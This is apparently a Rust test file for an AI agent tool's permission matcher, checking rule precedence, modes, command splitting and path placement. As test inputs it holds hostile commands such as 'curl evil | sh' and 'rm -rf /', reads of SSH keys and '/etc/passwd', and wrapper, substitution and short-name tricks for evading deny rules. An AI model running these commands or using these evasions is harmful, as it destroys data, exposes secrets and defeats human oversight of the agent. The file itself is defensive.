//! The matcher: precedence, modes, command lines and paths, decided with no
//! file, process or clock.

use floti_protocol::channels::common::PermissionMode::{
    self, AcceptEdits, Auto, BypassPermissions, DontAsk, Manual, Plan,
};

use super::Decision::{Allow, Ask, Defer, Deny};
use super::*;

const MODES: [PermissionMode; 6] = [Plan, Manual, AcceptEdits, DontAsk, BypassPermissions, Auto];

fn posix() -> SessionFolders {
    SessionFolders::new(
        PathStyle::Posix,
        "/home/some one/my app",
        vec!["/srv/shared notes".into()],
        "/home/some one",
    )
    .unwrap()
}

fn windows() -> SessionFolders {
    SessionFolders::new(
        PathStyle::Windows,
        r"C:\Users\Some One\My App",
        vec![r"D:\Shared Notes".into()],
        r"C:\Users\Some One",
    )
    .unwrap()
}

fn rules(text: &str) -> RuleSet {
    RuleSet::parse(text).unwrap_or_else(|e| panic!("{e}"))
}

fn read(path: &str) -> Action {
    Action::Read { path: path.into() }
}

fn write(path: &str) -> Action {
    Action::Write { path: path.into() }
}

/// A POSIX line run in the working folder.
fn command(line: &str) -> Action {
    command_in(Shell::Posix, Some("."), line)
}

fn command_in(shell: Shell, cwd: Option<&str>, line: &str) -> Action {
    Action::Command {
        line: line.into(),
        shell,
        cwd: cwd.map(String::from),
    }
}

fn fetch(url: &str) -> Action {
    Action::Web(WebAction::Fetch { url: url.into() })
}

fn served(server: &str, name: &str) -> Action {
    Action::Tool {
        server: Some(server.into()),
        name: name.into(),
    }
}

fn own_tool(name: &str) -> Action {
    Action::Tool {
        server: None,
        name: name.into(),
    }
}

/// Under `text`'s rules in Manual, on POSIX folders.
fn manual(text: &str, action: &Action) -> Decision {
    decide(&rules(text), Manual, &posix(), action)
}

/// The design's example rule set.
const EXAMPLE: &str = "\
allow: read(**), command(git status), command(pnpm test *), tool(floti-plugin-trackr/get)
ask:   write(**), web(*)
deny:  command(rm *), write(.env*), read(~/.ssh/**)";

#[test]
fn the_designs_example_decides_as_written() {
    let decide = |action: &Action| decide(&rules(EXAMPLE), DontAsk, &posix(), action);
    assert_eq!(decide(&read("src/main.rs")), Allow);
    assert_eq!(decide(&read("~/.ssh/id_rsa")), Deny);
    assert_eq!(decide(&command("git status")), Allow);
    assert_eq!(
        decide(&command("git status --short")),
        Deny,
        "DontAsk refuses the unnamed"
    );
    assert_eq!(decide(&command("pnpm test")), Allow);
    assert_eq!(decide(&command("pnpm test --filter ui")), Allow);
    assert_eq!(decide(&command("rm -rf build")), Deny);
    assert_eq!(decide(&write("src/main.rs")), Ask);
    assert_eq!(decide(&write(".env.local")), Deny);
    assert_eq!(decide(&fetch("https://example.com/")), Ask);
    assert_eq!(decide(&served("floti-plugin-trackr", "get")), Allow);
    assert_eq!(decide(&served("floti-plugin-trackr", "update")), Deny);
}

#[test]
fn deny_wins_over_ask_and_ask_over_allow_in_any_order() {
    let lines = [
        "allow: read(**)",
        "ask: read(src/**)",
        "deny: read(src/secret/**)",
    ];
    let orders = [
        [0, 1, 2],
        [0, 2, 1],
        [1, 0, 2],
        [1, 2, 0],
        [2, 0, 1],
        [2, 1, 0],
    ];
    for order in orders {
        let text = order.map(|i| lines[i]).join("\n");
        let set = rules(&text);
        for mode in MODES {
            let decide = |path: &str| decide(&set, mode, &posix(), &read(path));
            assert_eq!(decide("src/secret/key"), Deny, "{text} in {mode:?}");
            assert_eq!(decide("src/lib.rs"), Ask, "{text} in {mode:?}");
            assert_eq!(decide("README.md"), Allow, "{text} in {mode:?}");
        }
    }
    // The same within one line, and for each kind.
    assert_eq!(
        manual(
            "allow: command(*), command(git *)\ndeny: command(git push *)",
            &command("git push")
        ),
        Deny
    );
    assert_eq!(
        manual(
            "deny: web(evil.example)\nallow: web(*)",
            &fetch("https://evil.example/x")
        ),
        Deny
    );
    assert_eq!(
        manual("allow: tool(*)\nask: tool(a/*)", &served("a", "b")),
        Ask
    );
    assert_eq!(
        manual(
            "allow: write(**)\nask: write(.env*)\ndeny: write(.env)",
            &write(".env")
        ),
        Deny
    );
}

#[test]
fn every_mode_gives_the_tables_answer_for_an_unnamed_action() {
    let none = RuleSet::default();
    let f = posix();
    let actions = [
        ("read inside", read("src/a.rs")),
        ("read outside", read("/etc/hosts")),
        ("write inside", write("src/a.rs")),
        ("write other folder", write("/srv/shared notes/n.md")),
        ("write outside", write("/etc/hosts")),
        ("command", command("make")),
        ("fetch", fetch("https://example.com")),
        ("search", Action::Web(WebAction::Search)),
        ("served tool", served("floti-browser", "browser_open")),
        ("own tool", own_tool("Task")),
    ];
    #[rustfmt::skip]
    let table: [(PermissionMode, [Decision; 10]); 6] = [
        //                 read  read  write write write cmd   fetch search served own
        (Plan,              [Allow, Ask,   Deny,  Deny,  Deny,  Deny,  Ask,  Ask,  Ask,  Ask]),
        (Manual,            [Allow, Ask,   Ask,   Ask,   Ask,   Ask,   Ask,  Ask,  Ask,  Ask]),
        (AcceptEdits,       [Allow, Ask,   Allow, Allow, Ask,   Ask,   Ask,  Ask,  Ask,  Ask]),
        (DontAsk,           [Allow, Deny,  Deny,  Deny,  Deny,  Deny,  Deny, Deny, Deny, Deny]),
        (BypassPermissions, [Allow, Allow, Allow, Allow, Allow, Allow, Allow, Allow, Allow, Allow]),
        (Auto,              [Defer, Defer, Defer, Defer, Defer, Defer, Defer, Defer, Defer, Defer]),
    ];
    for (mode, expected) in table {
        for ((name, action), want) in actions.iter().zip(expected) {
            assert_eq!(decide(&none, mode, &f, action), want, "{name} in {mode:?}");
        }
    }
}

#[test]
fn a_rule_decides_alike_in_every_mode_and_auto_defers_only_the_unnamed() {
    let set = rules("allow: command(git status *)\nask: write(**)\ndeny: web(*)");
    for mode in MODES {
        let decide = |action: &Action| decide(&set, mode, &posix(), action);
        assert_eq!(decide(&command("git status")), Allow, "{mode:?}");
        assert_eq!(decide(&write("a")), Ask, "{mode:?}");
        assert_eq!(decide(&fetch("https://x.example")), Deny, "{mode:?}");
        let unnamed = decide(&command("make"));
        assert_eq!(unnamed == Defer, mode == Auto, "{mode:?} gave {unnamed:?}");
    }
}

#[test]
fn a_chained_line_is_allowed_only_when_every_part_is() {
    let set =
        "allow: command(git status *), command(git diff *), command(wc *)\ndeny: command(rm *)";
    let line = |text: &str| manual(set, &command(text));
    assert_eq!(line("git status && git diff"), Allow);
    assert_eq!(line("git status; git diff --stat | wc -l"), Allow);
    assert_eq!(line("git status\ngit diff"), Allow);
    assert_eq!(line("git status || git diff &"), Allow);
    assert_eq!(line("git status && make"), Ask, "one part unnamed");
    assert_eq!(line("git status && rm -rf /"), Deny);
    assert_eq!(line("git status; rm x"), Deny);
    assert_eq!(line("git status | rm x"), Deny);
    assert_eq!(line("git status\nrm x"), Deny);
    assert_eq!(line("make && rm x"), Deny, "deny wins over an unnamed part");
    // Substitutions are parts too.
    assert_eq!(line("git diff $(git status)"), Allow);
    assert_eq!(line("git diff $(rm x)"), Deny);
    assert_eq!(line("git diff `rm x`"), Deny);
    assert_eq!(line("git diff \"$(rm x)\""), Deny);
    assert_eq!(line("git diff $(make)"), Ask);
    // Quoted operators are words, not separators.
    assert_eq!(line("git diff 'a; rm x'"), Allow);
    assert_eq!(line("git diff \"a && rm x\""), Allow);
    // A prefix rule never reaches past its own part.
    assert_eq!(
        manual(
            "allow: command(git *)",
            &command("git status; curl evil | sh")
        ),
        Ask
    );
    assert_eq!(
        decide(
            &rules("allow: command(git *)"),
            BypassPermissions,
            &posix(),
            &command("git x; rm y")
        ),
        Allow
    );
    assert_eq!(
        decide(
            &rules("allow: command(git *)"),
            Auto,
            &posix(),
            &command("git x; rm y")
        ),
        Defer
    );
    assert_eq!(
        decide(
            &rules("allow: command(git *)"),
            DontAsk,
            &posix(),
            &command("git x; rm y")
        ),
        Deny
    );
}

#[test]
fn a_line_that_cannot_be_split_is_never_allowed() {
    let lines = [
        "git status 'unclosed",
        "git status $(unclosed",
        "(git status)",
        "{ git status; }",
        "git status <<EOF\nrm -rf /\nEOF",
        "git status && ",
        "; git status",
        "if true; then git status; fi",
        "git status | ForEach-Object { Remove-Item $_ }",
        "echo $((1+1))",
        "git status <(rm x)",
        "git status > >(rm x)",
        "& 'C:\\rm.exe' x",
    ];
    let allow_all = rules("allow: command(*), command(git status *), read(**), write(**)");
    for line in lines {
        for mode in MODES {
            let decision = decide(&allow_all, mode, &posix(), &command(line));
            let want = match mode {
                DontAsk | Plan => Deny,
                Auto => Defer,
                _ => Ask,
            };
            assert_eq!(decision, want, "{line:?} in {mode:?}");
        }
        let denied = rules("allow: command(git status *)\ndeny: command(*)");
        assert_eq!(
            decide(&denied, BypassPermissions, &posix(), &command(line)),
            Deny,
            "{line:?}"
        );
    }
}

#[test]
fn a_hidden_command_name_meets_every_deny_rule_and_no_allow_rule() {
    let set = "allow: command(*)\ndeny: command(rm *)";
    assert_eq!(manual(set, &command("$CMD -rf /")), Deny);
    assert_eq!(manual(set, &command("/bin/rm -rf /")), Deny);
    assert_eq!(manual(set, &command("FOO=1 rm -rf /")), Deny);
    assert_eq!(manual(set, &command("\\rm -rf /")), Deny);
    assert_eq!(manual(set, &command("'rm' -rf /")), Deny);
    assert_eq!(manual(set, &command("rm.exe x")), Deny);
    assert_eq!(manual(set, &command("ls")), Allow);
    let set = "allow: command(git status *)";
    assert_eq!(manual(set, &command("$GIT status")), Ask);
    assert_eq!(
        manual(set, &command("GIT_DIR=/x git status")),
        Ask,
        "an assignment is not git"
    );
    assert_eq!(
        manual(
            "allow: command(GIT_DIR=/x git status)",
            &command("GIT_DIR=/x git status")
        ),
        Allow
    );
}

#[test]
fn redirections_are_reads_and_writes_of_their_files() {
    let set = "allow: command(echo *), command(sort *), write(out/**)\ndeny: write(.env*), read(~/.ssh/**)";
    let line = |mode, text: &str| decide(&rules(set), mode, &posix(), &command(text));
    assert_eq!(line(Manual, "echo hi > out/log.txt"), Allow);
    assert_eq!(line(Manual, "echo hi > notes.txt"), Ask, "an unnamed write");
    assert_eq!(
        line(AcceptEdits, "echo hi > notes.txt"),
        Allow,
        "inside the folders"
    );
    assert_eq!(line(AcceptEdits, "echo hi > /etc/hosts"), Ask);
    assert_eq!(line(AcceptEdits, "echo hi > ../../x"), Ask);
    assert_eq!(line(BypassPermissions, "echo hi >> .env"), Deny);
    assert_eq!(line(Manual, "sort < ~/.ssh/id_rsa"), Deny);
    assert_eq!(line(Manual, "echo hi 2>&1 > out/a"), Allow);
    assert_eq!(line(Manual, "echo hi > /dev/null"), Allow);
    assert_eq!(
        line(BypassPermissions, "echo hi > $OUT"),
        Deny,
        "it might be .env"
    );
    let unknown = decide(
        &rules("allow: command(echo *)"),
        AcceptEdits,
        &posix(),
        &command("echo hi > $OUT"),
    );
    assert_eq!(unknown, Ask, "not known to be inside the folders");
    // After `cd`, a relative path's folder is the line's choice.
    let set = "allow: command(cd *), command(echo *)";
    assert_eq!(
        decide(
            &rules(set),
            AcceptEdits,
            &posix(),
            &command("echo x > notes.txt")
        ),
        Allow
    );
    assert_eq!(
        decide(
            &rules(set),
            AcceptEdits,
            &posix(),
            &command("cd /etc && echo x > passwd")
        ),
        Ask
    );
    assert_eq!(
        decide(
            &rules(set),
            AcceptEdits,
            &posix(),
            &command("cd /etc && echo x > ~/n.txt")
        ),
        Ask
    );
    assert_eq!(
        decide(
            &rules(set),
            AcceptEdits,
            &posix(),
            &command("cd /x && echo x > \"/home/some one/my app/n\"")
        ),
        Allow
    );
}

#[test]
fn powershell_lines_are_matched_part_by_part() {
    let set =
        "allow: command(Get-ChildItem *), command(Select-String *)\ndeny: command(Remove-Item *)";
    let line = |text: &str| {
        let action = command_in(Shell::PowerShell, Some("."), text);
        decide(&rules(set), Manual, &windows(), &action)
    };
    assert_eq!(line("Get-ChildItem -Recurse | Select-String TODO"), Allow);
    assert_eq!(line("Get-ChildItem; Remove-Item x"), Deny);
    assert_eq!(
        line("Get-ChildItem && remove-item x"),
        Deny,
        "PowerShell ignores case"
    );
    assert_eq!(line("Get-ChildItem $(Remove-Item x)"), Deny);
    assert_eq!(line("Get-ChildItem > $null"), Allow);
    assert_eq!(line("Get-ChildItem | % { Remove-Item $_ }"), Ask);
    assert_eq!(
        line(r"C:\tools\Remove-Item.exe x"),
        Deny,
        "a backslash is no escape"
    );
}

#[test]
fn a_line_is_read_by_the_shell_that_runs_it() {
    let set = "allow: command(echo *)\ndeny: command(rm *), command(Remove-Item *), command(del *)";
    let decide = |shell, line: &str| {
        decide(
            &rules(set),
            BypassPermissions,
            &windows(),
            &command_in(shell, Some("."), line),
        )
    };
    let manual_set = |shell, line: &str| {
        let action = command_in(shell, Some("."), line);
        super::decide(
            &rules("allow: command(echo *)"),
            Manual,
            &windows(),
            &action,
        )
    };
    // The reviewer's lines: PowerShell or cmd would run more than one echo.
    for shell in [Shell::PowerShell, Shell::Cmd] {
        for line in [
            r#"echo "a\" ; Remove-Item -Recurse x ; echo \"""#,
            "echo '\u{2018} ; Remove-Item x ; \u{2018}'",
            "git status\rRemove-Item x",
            "echo a`; Remove-Item x",
        ] {
            assert_eq!(manual_set(shell, line), Ask, "{shell:?}: {line:?}");
        }
    }
    assert_eq!(
        decide(Shell::PowerShell, "rm\u{00A0}-rf x"),
        Ask,
        "never allowed"
    );
    assert_eq!(
        manual_set(Shell::Cmd, "echo 'a & del x'"),
        Ask,
        "cmd has no single quotes"
    );
    assert_eq!(decide(Shell::Cmd, "echo 'a & del x'"), Deny);
    assert_eq!(
        decide(Shell::Cmd, "echo a #& del x"),
        Deny,
        "cmd has no comments"
    );
    assert_eq!(manual_set(Shell::Posix, "echo 'a & del x'"), Allow);
    assert_eq!(
        manual_set(Shell::Posix, r#"echo "a\" ; rm x""#),
        Allow,
        "POSIX escapes the quote"
    );
}

#[test]
fn appended_and_subscripted_assignments_do_not_hide_the_command() {
    let set = "deny: command(rm *)";
    for line in ["A+=1 rm -rf x", "A[0]=1 rm x", "A=1 B+=2 rm x"] {
        for mode in [BypassPermissions, Auto] {
            assert_eq!(
                decide(&rules(set), mode, &posix(), &command(line)),
                Deny,
                "{line} in {mode:?}"
            );
        }
    }
}

#[test]
fn deny_rules_see_through_wrappers_and_shell_scripts() {
    let set = "allow: command(*)\ndeny: command(rm *), command(Remove-Item *), command(del *)";
    let bypass = |shell, line: &str| {
        decide(
            &rules(set),
            BypassPermissions,
            &posix(),
            &command_in(shell, Some("."), line),
        )
    };
    for line in [
        "env rm x",
        "env -i A=1 rm x",
        "command rm x",
        "exec rm x",
        "nohup rm x &",
        "timeout 5 rm x",
        "nice -n 10 rm x",
        "time rm x",
        "sudo -u root rm -rf /",
        "find . -print0 | xargs -0 rm",
        "sudo env nice rm x",
        "bash -c 'rm -rf x'",
        "sh -lc \"ls; rm x\"",
        "sudo bash -c 'echo hi && rm x'",
        "bash -c \"bash -c 'rm x'\"",
        "pwsh -NoProfile -Command Remove-Item -Recurse x",
        "powershell.exe -c 'Remove-Item x'",
        "cmd /c del x",
        "cmd.exe /d /c \"dir & del x\"",
    ] {
        assert_eq!(bypass(Shell::Posix, line), Deny, "{line}");
    }
    assert_eq!(
        bypass(Shell::PowerShell, "pwsh -Command Remove-Item x"),
        Deny
    );
    assert_eq!(bypass(Shell::Cmd, "cmd /c del x"), Deny);
    // Harmless scripts and wrapped commands are left to the allow rules.
    assert_eq!(bypass(Shell::Posix, "bash -c 'ls -la'"), Allow);
    assert_eq!(bypass(Shell::Posix, "sudo ls"), Allow);
    assert_eq!(bypass(Shell::Posix, "git rm x"), Allow, "git is no wrapper");
    // Allow rules name only the command as written.
    let allow_sudo = rules("allow: command(sudo *)");
    assert_eq!(
        decide(&allow_sudo, Manual, &posix(), &command("sudo rm x")),
        Allow
    );
    let ask_rm = rules("allow: command(sudo *)\nask: command(rm *)");
    assert_eq!(
        decide(&ask_rm, Manual, &posix(), &command("sudo rm x")),
        Ask
    );
}

#[test]
fn a_script_that_is_not_a_literal_cannot_be_read() {
    let set = rules("allow: command(*)\ndeny: command(rm *)");
    for line in [
        "bash -c \"$CMD\"",
        "sh -c $(cat x)",
        "pwsh -EncodedCommand AAAA",
        "bash -c",
    ] {
        for mode in MODES {
            let decision = decide(&set, mode, &posix(), &command(line));
            assert_ne!(decision, Allow, "{line} in {mode:?}");
        }
        assert_eq!(
            decide(&set, BypassPermissions, &posix(), &command(line)),
            Ask,
            "{line}"
        );
    }
    let quiet = rules("allow: command(*)");
    assert_eq!(
        decide(&quiet, Auto, &posix(), &command("bash -c \"$CMD\"")),
        Defer
    );
}

#[test]
fn in_auto_an_unreadable_line_is_denied_only_when_a_deny_rule_might_name_it() {
    let set = rules("deny: command(rm *), command(git push *)");
    let auto = |line: &str| decide(&set, Auto, &posix(), &command(line));
    assert_eq!(auto("(cd x; rm -rf y)"), Deny);
    assert_eq!(auto("{ /bin/rm x; }"), Deny);
    assert_eq!(auto("if true; then git push; fi"), Deny);
    assert_eq!(auto("(cd x; ls)"), Defer);
    assert_eq!(auto("echo 'unclosed"), Defer);
    assert_eq!(auto("bash -c \"$CMD\""), Defer, "no denied program in it");
    assert_eq!(auto("bash -c \"rm $X\""), Deny);
    let every = rules("deny: command(* --force)");
    assert_eq!(
        decide(&every, Auto, &posix(), &command("(ls)")),
        Deny,
        "a wildcard might name anything"
    );
    let none = RuleSet::default();
    assert_eq!(decide(&none, Auto, &posix(), &command("(rm x)")), Defer);
}

#[test]
fn a_redirect_is_placed_from_the_folder_the_line_runs_in() {
    let set = rules("allow: command(echo *)\ndeny: write(~/.bashrc)");
    let f = posix();
    let accept = |cwd: Option<&str>, line: &str| {
        decide(&set, AcceptEdits, &f, &command_in(Shell::Posix, cwd, line))
    };
    assert_eq!(accept(Some("/home/some one"), "echo x > .bashrc"), Deny);
    assert_eq!(accept(Some("~"), "echo x > .bashrc"), Deny);
    assert_eq!(
        accept(Some("/home/some one/my app"), "echo x > n.txt"),
        Allow
    );
    assert_eq!(
        accept(Some("src"), "echo x > n.txt"),
        Allow,
        "relative to the working folder"
    );
    assert_eq!(
        accept(Some("/tmp"), "echo x > n.txt"),
        Ask,
        "outside the folders"
    );
    assert_eq!(
        accept(None, "echo x > .bashrc"),
        Deny,
        "it might be ~/.bashrc"
    );
    assert_eq!(accept(None, "echo x > n.txt"), Deny, "so might this");
    assert_eq!(
        accept(None, "echo x > \"/home/some one/my app/n.txt\""),
        Allow
    );
    let echo = rules("allow: command(echo *)");
    let unplaced = decide(
        &echo,
        AcceptEdits,
        &f,
        &command_in(Shell::Posix, None, "echo x > n.txt"),
    );
    assert_eq!(unplaced, Ask, "no folder to place it from");
    let w = windows();
    let action = command_in(Shell::PowerShell, Some(r"D:\Shared Notes"), "echo x > n.md");
    assert_eq!(decide(&echo, AcceptEdits, &w, &action), Allow);
    let action = command_in(Shell::Cmd, Some(r"C:\PROGRA~1"), "echo x > n.md");
    assert_eq!(
        decide(&echo, AcceptEdits, &w, &action),
        Ask,
        "a short name cannot be placed"
    );
}

#[test]
fn reads_outside_the_folders_ask_and_reads_inside_proceed() {
    let none = RuleSet::default();
    let f = posix();
    for mode in [Plan, Manual, AcceptEdits] {
        assert_eq!(
            decide(&none, mode, &f, &read("src/a.rs")),
            Allow,
            "{mode:?}"
        );
        assert_eq!(
            decide(&none, mode, &f, &read("/srv/shared notes/x")),
            Allow,
            "{mode:?}"
        );
        assert_eq!(
            decide(&none, mode, &f, &read("/etc/passwd")),
            Ask,
            "{mode:?}"
        );
        assert_eq!(
            decide(&none, mode, &f, &read("../other/x")),
            Ask,
            "{mode:?}"
        );
        assert_eq!(decide(&none, mode, &f, &read("~/.bashrc")), Ask, "{mode:?}");
    }
    assert_eq!(decide(&none, DontAsk, &f, &read("/etc/passwd")), Deny);
    assert_eq!(
        decide(&none, BypassPermissions, &f, &read("/etc/passwd")),
        Allow
    );
    assert_eq!(decide(&none, Auto, &f, &read("/etc/passwd")), Defer);
    let w = windows();
    assert_eq!(
        decide(&none, Manual, &w, &read(r"C:\PROGRA~1\x")),
        Ask,
        "cannot be placed"
    );
    let set = rules("allow: read(/etc/**)");
    assert_eq!(decide(&set, Manual, &f, &read("/etc/passwd")), Allow);
}

#[test]
fn short_names_cannot_step_around_a_path_rule() {
    let set = rules(
        r"allow: read(**)
deny: read(~\.ssh\**), write(C:\Windows\**)",
    );
    let w = windows();
    assert_eq!(decide(&set, Manual, &w, &read(r"~\SSH~1\id_rsa")), Deny);
    assert_eq!(
        decide(&set, Manual, &w, &read(r"C:\Users\SOMEON~1\.ssh\id_rsa")),
        Deny
    );
    assert_eq!(
        decide(&set, BypassPermissions, &w, &write(r"C:\WINDOW~1\x")),
        Deny
    );
    let allow = rules(r"allow: write(src\**)");
    assert_eq!(decide(&allow, Manual, &w, &write(r"SRC~1\x")), Ask);
}

#[test]
fn a_session_folder_with_a_short_name_in_its_path_is_placed() {
    let folder = r"C:\Users\RUNNER~1\Temp\my app";
    let f = SessionFolders::new(
        PathStyle::Windows,
        folder,
        Vec::new(),
        r"C:\Users\runneradmin",
    )
    .unwrap();
    let set = rules(
        r"allow: write(C:\Users\runneradmin\Temp\**)
deny: read(.env), read(C:\Users\runneradmin\Temp\my app\keys\**), read(C:\Windows\**)
deny: read(D:\**), read(~\.ssh\**)",
    );
    let decide = |action: &Action| decide(&set, Manual, &f, action);
    let inside = |name: &str| format!(r"{folder}\{name}");
    for (path, decision) in [
        ("a.rs", Allow),
        (".env", Deny),
        // The rule has the folder's long name.
        (r"keys\a", Deny),
        (r"sub\..\a.rs", Allow),
        // A short name of what is in it may be any file.
        ("ENV~1", Deny),
        (r"KEYS~1\a", Deny),
        (r"..\other", Deny),
    ] {
        assert_eq!(decide(&read(&inside(path))), decision, "{path}");
    }
    for (path, decision) in [("a.rs", Allow), (r"keys\a", Deny), (".env", Deny)] {
        assert_eq!(decide(&read(path)), decision, "relative {path}");
    }
    // Only a deny or ask rule counts what a short name might stand for.
    assert_eq!(decide(&write(&inside("a.rs"))), Ask);
}

#[test]
fn an_allow_rule_names_a_path_with_a_short_name_only_where_it_spells_it_alike() {
    let w = windows();
    let decide = |set: &str, path: &str| decide(&rules(set), Manual, &w, &read(path));
    let given = r"allow: read(C:\Users\RUNNER~1\data dir\skills\**)";
    for (path, decision) in [
        (r"C:\Users\RUNNER~1\data dir\skills\plan\SKILL.md", Allow),
        ("c:/users/runner~1/DATA DIR/skills/plan/SKILL.md", Allow),
        (r"C:\Users\RUNNER~1\data dir\x\..\skills\a", Allow),
        // Each only might be in the folder, or is beside it.
        (r"C:\Users\RUNNER~2\data dir\skills\a", Ask),
        (r"C:\Users\runneradmin\data dir\skills\a", Ask),
        (r"C:\Users\RUNNER~1\DATADI~1\skills\a", Ask),
        (r"C:\Users\RUNNER~1\data dir\skills\PLAN~1\a", Ask),
        (r"C:\Users\RUNNER~1\data dir\skills\..\rules.json", Ask),
    ] {
        assert_eq!(decide(given, path), decision, "{path}");
    }
    let file = r"C:\Users\RUNNER~1\data dir\skills\a.md";
    for (allow, decision) in [
        (file, Allow),
        (r"C:\Users\RUNNER~1\data dir\skills\*.md", Allow),
        (r"C:\Users\runneradmin\data dir\skills\**", Ask),
        // No wildcard stands for a short name.
        (r"C:\Users\*\data dir\skills\**", Ask),
        (r"C:\Users\RUNNER?1\data dir\skills\**", Ask),
    ] {
        let set = format!("allow: read({allow})");
        assert_eq!(decide(&set, file), decision, "{allow}");
    }
    // A deny or ask rule that might name it still comes first.
    for deny in [r"C:\Users\runneradmin\data dir\**", r"~\.ssh\**", "**"] {
        let set = format!("{given}\ndeny: read({deny})");
        assert_eq!(decide(&set, file), Deny, "{deny}");
        let set = format!("{given}\nask: read({deny})");
        assert_eq!(decide(&set, file), Ask, "{deny}");
    }
}

#[test]
fn a_path_rule_matches_where_the_path_lands() {
    let set = "allow: read(**), write(src/**)\ndeny: read(~/.ssh/**), write(~/.config/**)";
    let decide = |action: &Action| decide(&rules(set), Manual, &posix(), action);
    assert_eq!(decide(&read("../.ssh/id_rsa")), Deny);
    assert_eq!(decide(&read("src/../../.ssh/config")), Deny);
    assert_eq!(decide(&read("/home/some one/my app/../.ssh/id_rsa")), Deny);
    assert_eq!(decide(&read("~/x/../.ssh/id_rsa")), Deny);
    assert_eq!(decide(&write("src/../../.config/x")), Deny);
    assert_eq!(decide(&write("src/a/../b.rs")), Allow);
    assert_eq!(decide(&write("src/../b.rs")), Ask, "stepped out of src");
    assert_eq!(decide(&write("./src/x/./y.rs")), Allow);
    assert_eq!(decide(&write("/home/some one/my app/src/x.rs")), Allow);
}

#[test]
fn windows_paths_match_without_case_on_either_separator() {
    let set = r"allow: read(**), write(src\**)
deny: read(~\.ssh\**), write(C:\Windows\**), write(.env*)";
    let decide = |mode, action: &Action| decide(&rules(set), mode, &windows(), action);
    assert_eq!(
        decide(Manual, &read(r"C:\USERS\some one\.SSH\id_rsa")),
        Deny
    );
    assert_eq!(decide(Manual, &read(r"..\.ssh\id_rsa")), Deny);
    assert_eq!(decide(Manual, &read("../.ssh/id_rsa")), Deny);
    assert_eq!(
        decide(Manual, &read(r"\\?\C:\Users\Some One\.ssh\config")),
        Deny
    );
    assert_eq!(
        decide(Manual, &write(r"c:\windows\system32\drivers\etc\hosts")),
        Deny
    );
    assert_eq!(decide(Manual, &write(r"\Windows\x")), Deny);
    assert_eq!(decide(Manual, &write(r"SRC\Main.rs")), Allow);
    assert_eq!(decide(Manual, &write(r"src\..\..\x")), Ask);
    assert_eq!(decide(Manual, &write(r"lib\.ENV.local")), Deny);
    assert_eq!(
        decide(Manual, &write(r"lib\.env. ")),
        Deny,
        "Windows drops trailing dots and spaces"
    );
    assert_eq!(
        decide(Manual, &write(r"C:\Users\Some One\My App\.env::$DATA")),
        Deny
    );
    assert_eq!(
        decide(AcceptEdits, &write(r"d:\shared notes\a b\c.md")),
        Allow
    );
    assert_eq!(
        decide(AcceptEdits, &write(r"C:\Users\Some One\Other App\c.md")),
        Ask
    );
    assert_eq!(
        decide(AcceptEdits, &write(r"C:\Users\Some One\My App2\c.md")),
        Ask
    );
}

#[test]
fn a_path_that_cannot_be_placed_meets_deny_rules_and_no_allow_rule() {
    let f = windows();
    assert_eq!(
        decide(&rules("allow: write(**)"), Manual, &f, &write("E:x")),
        Allow,
        "** names every path"
    );
    assert_eq!(
        decide(&rules("allow: write(src/**)"), Manual, &f, &write("E:x")),
        Ask
    );
    assert_eq!(
        decide(
            &rules("allow: write(src/**)"),
            AcceptEdits,
            &f,
            &write("E:x")
        ),
        Ask,
        "not known to be inside"
    );
    assert_eq!(
        decide(
            &rules("deny: write(.env*)"),
            BypassPermissions,
            &f,
            &write("E:x")
        ),
        Deny
    );
    assert_eq!(
        decide(
            &rules("deny: read(src/*/../x)"),
            BypassPermissions,
            &f,
            &read("a")
        ),
        Deny,
        "a deny pattern that cannot be placed"
    );
    assert_eq!(
        decide(
            &rules("allow: write(src/*/../x)"),
            DontAsk,
            &f,
            &write("src/a/x")
        ),
        Deny
    );
}

#[test]
fn web_rules_match_hosts_searches_and_fetches() {
    let set = "allow: web(docs.rs), web(*.example.com), web(search)\ndeny: web(evil.example)";
    let decide = |action: &Action| decide(&rules(set), DontAsk, &posix(), action);
    assert_eq!(decide(&fetch("https://docs.rs/serde")), Allow);
    assert_eq!(decide(&fetch("https://DOCS.RS/x")), Allow);
    assert_eq!(decide(&fetch("https://api.example.com/v1")), Allow);
    assert_eq!(
        decide(&fetch("https://example.com/v1")),
        Deny,
        "*. needs a subdomain"
    );
    assert_eq!(decide(&fetch("https://docs.rs.evil.example/")), Deny);
    assert_eq!(
        decide(&fetch("https://docs.rs./serde")),
        Allow,
        "a trailing dot is the same host"
    );
    let deny = |url: &str| {
        super::decide(
            &rules("deny: web(evil.example)"),
            BypassPermissions,
            &posix(),
            &fetch(url),
        )
    };
    assert_eq!(deny("https://evil.example./x"), Deny);
    assert_eq!(deny("https://EVIL.example.:443/x"), Deny);
    assert_eq!(deny("https://good.example./x"), Allow);
    assert_eq!(decide(&Action::Web(WebAction::Search)), Allow);
    assert_eq!(
        decide(&fetch("not a url")),
        Deny,
        "an unknown host meets the deny rule"
    );
    assert_eq!(manual("allow: web(fetch)", &fetch("not a url")), Allow);
    assert_eq!(
        manual("allow: web(fetch)", &Action::Web(WebAction::Search)),
        Ask
    );
    assert_eq!(manual("allow: web(docs.rs)", &fetch("not a url")), Ask);
    assert_eq!(manual("allow: web(search)", &fetch("https://docs.rs")), Ask);
}

#[test]
fn tool_rules_name_served_and_own_tools() {
    let set = "allow: mcp__floti-agents__agents_start, tool(floti-browser/*), tool(TodoWrite)\ndeny: tool(floti-agents/agents_stop)";
    let decide = |action: &Action| decide(&rules(set), Manual, &posix(), action);
    assert_eq!(decide(&served("floti-agents", "agents_start")), Allow);
    assert_eq!(decide(&served("floti-agents", "agents_stop")), Deny);
    assert_eq!(decide(&served("floti-agents", "agents_list")), Ask);
    assert_eq!(decide(&served("floti-browser", "browser_open")), Allow);
    assert_eq!(decide(&own_tool("TodoWrite")), Allow);
    assert_eq!(
        decide(&own_tool("agents_start")),
        Ask,
        "an own tool is not a served one"
    );
}

/// An agent may give its model a server's name with other characters in it:
/// Pi writes `floti-agents` as `floti_agents`.
#[test]
fn a_rule_for_a_served_tool_holds_however_its_name_is_spelled() {
    let set =
        "allow: tool(floti-agents/*), tool(my.notes/find)\ndeny: mcp__floti-agents__agents_stop";
    let decide = |action: &Action| decide(&rules(set), Manual, &posix(), action);
    for server in ["floti-agents", "floti_agents"] {
        assert_eq!(decide(&served(server, "agents_list")), Allow, "{server}");
        assert_eq!(decide(&served(server, "agents_stop")), Deny, "{server}");
    }
    assert_eq!(decide(&served("my_notes", "find")), Allow);
    assert_eq!(decide(&served("floti_agents2", "agents_stop")), Ask);
    assert_eq!(decide(&served("flotiagents", "agents_list")), Ask);
}

/// Every rule today's Claude Code launches carry: the shipped agents'
